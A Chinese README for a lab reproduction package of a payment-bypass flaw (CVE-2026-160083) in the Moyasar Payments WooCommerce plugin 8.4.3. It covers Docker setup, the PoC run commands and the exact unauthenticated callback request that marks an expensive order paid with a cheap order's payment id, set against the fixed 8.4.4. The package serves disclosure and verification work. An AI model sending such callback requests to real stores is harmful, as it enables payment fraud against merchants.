# WordPress + WooCommerce + Moyasar Payments 8.4.3 —— 复现镜像与 CVE-2026-160083 复现交付

本目录是交付根目录：一个 WordPress 7.2 + WooCommerce 11.4.1 + **Moyasar Payments 8.4.3**
（单容器全栈，`role=repro`）复现镜像，同时携带 8.4.4 修复版作对照；以及
**CVE-2026-160083**（Moyasar Payments < 8.4.4，WooCommerce 支付插件 `handle_callback()` 未校验
支付归属/金额/币种/重放，持未付订单 key 的匿名买家可用便宜订单的已付 payment id 把昂贵订单
标记为已付；CVSS 3.1 7.5 HIGH，CWE-345）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、slimming 审计、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-160083.md`
- PoC：`poc/cve-2026-160083.py`；证据：`evidence/CVE-2026-160083.pcap`、
  `evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-160083-nvd-candidates.md`（关键词 `moyasar-payments`，通道 `cveorg`；
  NVD 网页未解析出 CVE 链接、种子 CPE 由 CVE.org 详情补全；命中 1 = 种子自身，候选 0，
  已选 0，未扩张）

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160083 | PASS | 110 | evidence/CVE-2026-160083.pcap | poc/cve-2026-160083.py | REPORT-CVE-2026-160083.md | 8.4.3: unauth GET /?wc-api=moyasar_callback&order_id=13&key=<own_key>&id=pay_lab_11f5c00217ab1737 -> HTTP 302 order-received; 1000.00 SAR order marked processing/paid with the cheap order's 10 SAR payment id (same id reused on order #14); controls: wrong key 403, no-id not paid; fixed 8.4.4 rejects the same request (pending + 'Moyasar payment rejected') |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 交付物

- 镜像：`moyasar-payments:8.4.3-day036`
  - digest：`sha256:d15786bbf25df76d6a8363911d1aeb960c4e345244dce2b591b05a9631c399bf`
  - 大小：约 494 MiB（517,707,662 bytes）
  - 导出 tar：位于**交付目录之外**的 `docker_tar/` 目录（与交付目录同级；用
    `ls docker_tar/moyasar-payments_*.tar` 自发现），sha256/字节数登记在 `MANIFEST.json` 的
    `image.tar_sha256`/`image.tar_bytes`；校验和以 MANIFEST 为准，不依赖 `.tar.sha256` 伴生文件
- 镜像内容（单容器全栈）：
  - `debian:bookworm-slim` + `apache2`（mod_php 8.2、rewrite、headers）+ PHP 8.2
    （mysql/xml/mbstring/curl/gd/zip/intl/bcmath）
  - `mariadb-server-core` 10.11.19（容器内 `127.0.0.1:3306`，数据目录 `/var/lib/mysql`）
  - WordPress 7.2（wordpress.org 官方包）+ WooCommerce 11.4.1
  - Moyasar Payments **8.4.3**（`/opt/moyasar/8.4.3`，默认启用）与 **8.4.4**
    （`/opt/moyasar/8.4.4`，设置 `MOYASAR_VERSION=8.4.4` 启用，作修复对照）
  - 实验脚手架 mu-plugin `/var/www/html/wp-content/mu-plugins/moyasar-lab.php`
    （模拟 `api.moyasar.com` + 预置/查看订单的 lab REST 端点，见下）
- 构建材料与源码分析材料已归档到兄弟目录 `moyasar-payments_8.4.3_build/`（不在交付目录内）
- 镜像瘦身审计（`slimming.profile=repro-rebuild`）：before `1132832231` bytes（未优化基线镜像）
  → after `517707662` bytes（本次交付镜像，降约 54%）；手段：多阶段构建（fetch 阶段只下载、运行阶段
  仅保留 WordPress/WooCommerce/插件）、`debian:bookworm-slim` 精简底座、用
  `mariadb-server-core`+`mariadb-client-core` 替代 `mariadb-server` 元包、`--no-install-recommends`、
  同层清理 apt lists/缓存/doc/man/locale、剔除多余 WP 主题（twenty*）与 akismet、`COPY --chown`
  避免额外 `chown -R` 层。明细见 `MANIFEST.json` 的 `image.slimming`。

## 导入镜像

```bash
# 从外部 docker_tar/ 目录导入（tar 不在交付目录内；文件名用通配符自发现）
docker load -i docker_tar/moyasar-payments_*.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^moyasar-payments:8\.4\.3-day036$' | head -1)
echo "$IMG"        # moyasar-payments:8.4.3-day036
# 若需要核对 tar：sha256sum docker_tar/moyasar-payments_*.tar 与 MANIFEST.json 的 image.tar_sha256 对照
```

## 启动

```bash
# 漏洞容器（Moyasar 8.4.3）
docker run -d --name moyasar-vuln  -p 127.0.0.1:18083:80 moyasar-payments:8.4.3-day036

# 修复对照容器（Moyasar 8.4.4，同一镜像，仅插件版本不同）
docker run -d --name moyasar-fixed -e MOYASAR_VERSION=8.4.4 -p 127.0.0.1:18084:80 moyasar-payments:8.4.3-day036

# 等就绪（首次约 20–40 秒：mariadb initdb + 建库 + 安装 WordPress/WooCommerce + 启用插件）
for i in $(seq 1 60); do
  a=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' 'http://127.0.0.1:18083/?rest_route=/moyasar-lab/v1/health' || true)
  b=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' 'http://127.0.0.1:18084/?rest_route=/moyasar-lab/v1/health' || true)
  [ "$a" = "200" ] && [ "$b" = "200" ] && break; sleep 2
done
curl -s --noproxy '*' 'http://127.0.0.1:18083/?rest_route=/moyasar-lab/v1/health'
# -> {"ok":true,"plugin_version":"8.4.3","woocommerce":"11.4.1","currency":"SAR","testmode":"yes"}
curl -s --noproxy '*' 'http://127.0.0.1:18084/?rest_route=/moyasar-lab/v1/health'
# -> {"ok":true,"plugin_version":"8.4.4",...}
```

- 端口：上面示例用固定映射 `127.0.0.1:18083/18084 -> 80`。若改用 `-P`（每次重新分配宿主端口），
  必须 `docker port <容器名>` 现查 —— **`-P` 每次端口都不同**，PoC/报告里的 18083/18084 不适用。
- 环境变量（可选）：
  - `MOYASAR_VERSION`（默认 `8.4.3`；设 `8.4.4` 装修复版作对照）
- 站点与默认凭据（实验用弱口令，见安全声明）：
  - 站点标题 `Moyasar Lab`；管理员 `admin` / `Moyasar-Admin-Passw0rd!2026`（`admin@moyasar.test`）
  - MariaDB：库 `wordpress`，用户 `wp` / `wppass`（仅容器内 `127.0.0.1`）
  - Moyasar 插件：testmode，`pk_test_moyasar_lab_2026` / `sk_test_moyasar_lab_2026`（实验假 key）
- 数据持久化：数据库在容器内 `/var/lib/mysql`。**不挂卷删容器即丢数据**；同一容器重启复用已安装的库
  （entrypoint 以数据库为准判断是否已安装，不会重跑安装）。
- 站点 URL 由请求 `Host` 头派生（`wp-config.php`），任意宿主端口映射都可用。

## 一键验证

```bash
# 漏洞：匿名用便宜单（10.00 SAR）已付 payment id 标记昂贵单（1000.00 SAR）已付
# （PoC 自动预置订单与 payment；见下方「实验专用改造」）
cd <本交付目录>
MOYASAR_CONTROL_TARGET=http://127.0.0.1:18084 \
  python3 poc/cve-2026-160083.py --target http://127.0.0.1:18083
# 末行: REPRO_VERDICT: PASS 8.4.3: unauth GET /?wc-api=moyasar_callback&order_id=...&id=pay_lab_...
#       -> HTTP 302 order-received; 1000.00 SAR order marked processing/paid with ... 10 SAR payment id ...

# 带抓包 + MANIFEST 回写（vul 插件 kit 的验证器；主机需有 dumpcap/tshark）
export MOYASAR_CONTROL_TARGET=http://127.0.0.1:18084
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-160083.py \
  --target http://127.0.0.1:18083 --cve CVE-2026-160083 \
  --capture-port 18083 --timeout 90 --update-manifest
# 末行: REPRO_VERIFY: PASS
```

PoC 输出的关键断言（全部 PASS 才判 PASS）：
- 8.4.3：回调 `GET /?wc-api=moyasar_callback&order_id=<昂贵单>&key=<其真实 order key>&id=<便宜单 payment id>`
  → `302` 到 `checkout/order-received/<昂贵单>/`；订单 `processing`/`is_paid=true`，
  `transaction_id` = 便宜单 payment id；同一 payment id 可再次标记第二张昂贵单。
- 对照：错误 order key → `403 Unauthorized Request`；无 payment id → 不被标记已付；
  修复版 8.4.4 收到同一请求 → 订单保持 `pending`，备注
  `Moyasar payment rejected: it does not match this order ...`。

## 镜像里的实验专用改造（与真实站点的差异）

1. **Moyasar HTTP API 由镜像内模拟**：mu-plugin `moyasar-lab.php` 在 WordPress `pre_http_request`
   层拦截 `https://api.moyasar.com/...`：`GET /v1/payments/<id>` 从
   `/var/lib/moyasar-lab/payments.json` 返回实验 payment 对象（未命中返回 404 `record_not_found`）。
   插件真实代码 `Moyasar_API::fetch_payment()`（`wp_remote_request`）路径不变；不需要外网、真实商户
   凭据或 TLS。
2. **订单/支付预置端点**（仅实验用，**无鉴权**）：
   - `POST /?rest_route=/moyasar-lab/v1/setup`：创建一张 10.00 SAR 便宜单（guest）与两张
     1000.00 SAR 昂贵单（guest，pending），并为便宜单登记一笔 `status=paid`、金额 1000 halala
     （10.00 SAR）、metadata `order_id`/`wc_order_key` 指向便宜单的 Moyasar payment，然后按正常
     支付流程把便宜单标记为 processing——等价于「攻击者自己下便宜单并付款 + 下昂贵单不付款」。
   - `GET /?rest_route=/moyasar-lab/v1/order/<id>&key=<order_key>`：凭订单 key 读回订单状态、
     `transaction_id`、订单备注。
   - `POST /?rest_route=/moyasar-lab/v1/payment`：为指定订单登记自定义 payment（备用）。
   - `GET /?rest_route=/moyasar-lab/v1/health`：版本/就绪检查。
3. 漏洞触发本身是对真实 `/?wc-api=moyasar_callback` 端点的一次未认证 HTTP GET，走 WooCommerce
   真实订单与 `key_is_valid()` 校验、插件真实 `handle_callback()` 代码。
4. 订单存储显式设为 legacy CPT（`woocommerce_custom_orders_table_enabled=no`，与插件声明的
   WC ≤ 8.5 时代一致）。
5. 容器内无 MTA：订单备注里可能出现 `Email "New order" failed to send: Could not instantiate mail
   function.`，属预期现象，不影响功能。

## 这个环境不展示什么（边界）

- 不展示真实 Moyasar 网关交互（3DS、tokenize、真实 `api.moyasar.com` 响应）——API 为镜像内模拟。
- 未覆盖 invoice 模式（`mode=invoice`）、webhook、authorized 状态分支、Apple Pay/STC Pay/Samsung Pay
  网关、并发/锁竞争、退款/捕获、HPOS 存储；未做其它 WordPress/WooCommerce 版本矩阵。
- 只证明 CVE-2026-160083 在 Moyasar Payments 8.4.3 上可复现、在 8.4.4 上被拒绝；不构成对真实
  商户站点的评估或利用工具。

## 安全声明

**这是漏洞复现实验镜像**：口令弱、明文 HTTP，且包含无鉴权的实验端点
（`/moyasar-lab/v1/*`，可创建订单/读取带 key 的订单状态）。**严禁**暴露到公网或任何不可信网络；
只在一次性本地/隔离环境运行，用完 `docker rm -f` 删除容器。不要在此镜像里放真实数据或真实
Moyasar 密钥。实验容器仅绑定 `127.0.0.1`；若使用 `-P` 会发布到宿主所有接口，务必自行加
`-p 127.0.0.1:<port>:80`。
